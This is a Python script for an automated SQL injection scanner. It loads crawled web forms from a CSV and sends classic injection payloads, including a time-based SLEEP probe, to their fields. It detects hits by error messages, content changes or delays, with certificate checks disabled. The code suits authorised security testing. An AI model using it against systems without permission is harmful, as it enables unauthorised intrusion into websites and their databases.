import requests, time, csv, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SQL_PAYLOADS = [
    ("' OR '1'='1", "High"),
    ("' OR '1'='2", "Medium"),
    ("' OR SLEEP(5) --", "High"),
    ("' OR 1=1 --", "High"),
    ("' OR 'a'='a", "Medium")
]

ERROR_MESSAGES = [
    "sql syntax", "mysql", "odbc",
    "syntax error", "unclosed quotation", "database error"
]

class SQLScanner:
    def __init__(self, forms):
        self.forms = forms
        self.results = []

    def test_form(self, form):
        print(f"\n- Checking form at {form['action']} (method: {form['method']})")
        for input_field in form['inputs']:
            if input_field['type'] in ['hidden','submit','button','file','password']:
                continue
            field_name = input_field['name']

            for payload, severity in SQL_PAYLOADS:
                test_data = {field_name: payload}
                try:
                    start = time.time()
                    if form['method'] == 'POST':
                        r = requests.post(form['action'], data=test_data, timeout=10, verify=False)
                    else:
                        r = requests.get(form['action'], params=test_data, timeout=10, verify=False)
                    delay = time.time() - start

                    evidence = []
                    detected_severity = severity
                    
                    if any(err in r.text.lower() for err in ERROR_MESSAGES):
                        evidence.append("error_message")
                        detected_severity = "High"
                    if "welcome" in r.text.lower() or len(r.text) > 500:
                        evidence.append("content_change")
                    if delay > 4 and "sleep" in payload.lower():
                        evidence.append("time_delay")
                        detected_severity = "High"

                    if evidence:
                        print(f"  payload: {payload} Evidence: {evidence}")
                        self.results.append({
                            'type': 'SQL Injection',
                            'url': form['action'],
                            'parameter': field_name,
                            'severity': detected_severity,
                            'payload': payload,
                            'evidence': ', '.join(evidence)
                        })
                        break

                except Exception as e:
                    pass
                time.sleep(0.3)

    def run(self):
        print("\n[*] Starting SQL Injection Testing...")
        for form in self.forms:
            self.test_form(form)
        print("\nSQL Injection test complete.")
        self.save_results()
        print(f"Total SQL Injection vulnerabilities found: {len(self.results)}")
        return self.results

    def save_results(self):
        with open("sql_results.csv", "w", newline='') as f:
            writer = csv.DictWriter(f, fieldnames=['type','url','parameter','severity','payload','evidence'])
            writer.writeheader()
            writer.writerows(self.results)
        print("Results saved to sql_results.csv")

def run_sql_test(forms):
    if not forms:
        return []
    scanner = SQLScanner(forms)
    return scanner.run()

def load_forms_from_csv(filename="crawler_forms.csv"):
    forms = []
    with open(filename, newline='') as f:
        reader = csv.DictReader(f)
        for row in reader:
            inputs = []
            for inp in row['Inputs'].split(","):
                name_type = inp.strip()
                if "(" in name_type and ")" in name_type:
                    name, typ = name_type.split("(")
                    typ = typ.replace(")", "")
                    inputs.append({'name': name.strip(), 'type': typ.strip()})
            forms.append({
                'url': row['Page'],
                'action': row['Action'],
                'method': row['Method'],
                'inputs': inputs
            })
    return forms

if __name__ == "__main__":
    forms = load_forms_from_csv("crawler_forms.csv")
    print(f"Loaded {len(forms)} forms from crawler output")
    scanner = SQLScanner(forms)
    scanner.run()